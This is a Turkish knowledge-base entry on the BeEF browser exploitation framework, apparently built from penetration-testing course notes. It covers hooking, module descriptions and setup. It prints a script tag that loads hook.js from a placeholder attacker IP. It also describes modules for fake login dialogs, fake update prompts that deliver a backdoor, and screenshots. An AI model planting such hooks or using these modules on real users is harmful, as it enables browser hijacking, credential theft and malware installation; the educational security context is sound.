---
baslik: "BeEF (Browser Exploitation Framework)"
etiketler: [arac, beef, siber-guvenlik, web-hacking, javascript-enjeksiyonu, oltalama]
kategori: varlik
olusturulma: 2026-04-08
guncelleme: 2026-04-08
kaynak_sayisi: 5
ilgili_kaynaklar: [114 Beef Giriş.txt, 115 Beef Nedir.txt, 116 Beef Kali Linux'te Hazır Yüklü Değilse.txt, 117 Hedefi Oltaya Takmak.txt, 119 Ekran Görüntülerini Almak.txt]
---

# BeEF (Browser Exploitation Framework)

**BeEF**, siber güvenlik/sızma testlerinde hedef sistemin web tarayıcılarındaki (Chrome, Firefox, Edge vb.) açıklıkları sömürmek ve kullanıcının tarayıcısını uzak bir komuta merkezinek (C&C) bir "zombi" (bot) gibi bağlamak için kullanılan açık kaynaklı bir istismar (exploitation) aracıdır.

Gücü, tek bir JavaScript dosyasının (`hook.js`) kurbanın tarayıcı seansında çalışmasına odaklanmasıdır. Sistem zaafiyetlerinden ziyade bir tarayıcı zafiyetini (veya direkt insani bir eksiği) sömürür.

## Temel Çalışma Mantığı (Oltaya Takmak - Hooking)
BeEF, başlatıldığında bir yönetim arayüzü sunar (genellikle `http://127.0.0.1:3000/ui/panel`). Arayüze varsayılan `beef` kullanıcı adı ve değiştirilen parolası ile erişilir.

Araç aktifken, şu JavaScript içeriğini ağda çalışır hale getirir:
```html
<script src="http://[SALDIRGAN_IP]:3000/hook.js"></script>
```

Saldırgan; sahte web siteleri ([[oltalama]]), zararlı pop-up'lar veya Ortadaki Adam ([[javascript-enjeksiyonu]]) yöntemleriyle bu satırın hedefin tarayıcısında okunmasını sağlar. JS dosyası çalışır çalışmaz sistem "Online Browsers" altına düşerek kontrol paneline (Zombi) eklenir. Kurban sekmeyi kapattığında kurban kontrolü yitirilir (gelişmiş modüller hedefin sekmeyi kapatmasını engellemeye yönelebilir).

## Popüler Saldırı Modülleri

- **Pretty Theft:** Kullanıcının aktifte bulunduğu sitede (veya farklı web alanlarında) birden "Oturum süreniz doldu, Facebook'a tekrar gidin" (veya YouTube vb.) şeklinde inandırıcı sahte bir diyalog penceresi yaratır.
- **Fake Notification Bar:** Kullanıcının tarayıcısında sahte bir "Güvenlik Güncellemesi Gerekiyor" veya "Flash Oynatıcı Eklentisi Eksik" uyarısı çıkartır. Kullanıcı "Run/Çalıştır" derse, hackerın arkada hazırladığı o asıl MSFVenom arka kapısı ([[zararli-yazilim|Backdoor]]) sisteme enjekte edilmiş olur (Sadece JavaScript yetkilerinden çıkıp tüm sistem yetkilerine geçiş sağlanır).
- **Spider Eye:** Hedefin tam o anki web ekran görüntüsünü (screenshot) çeker.

## Kurulum
Kali Linux kurulumlarında gelmezse direkt github reposu üzerinden çekilerek `. /install` komutu verilir. `config.yaml` içinden parolası değiştirmeden genelde sömürü panellerine (UI) giriş izni vermez.

## İlgili Sayfalar
- [[bettercap]] — BeEF payload'ını havadan (`hook.js`) ağdaki birine uçurmak için kullanılır.
- [[javascript-enjeksiyonu]] — BeEF'in asıl temelini atan teknik.
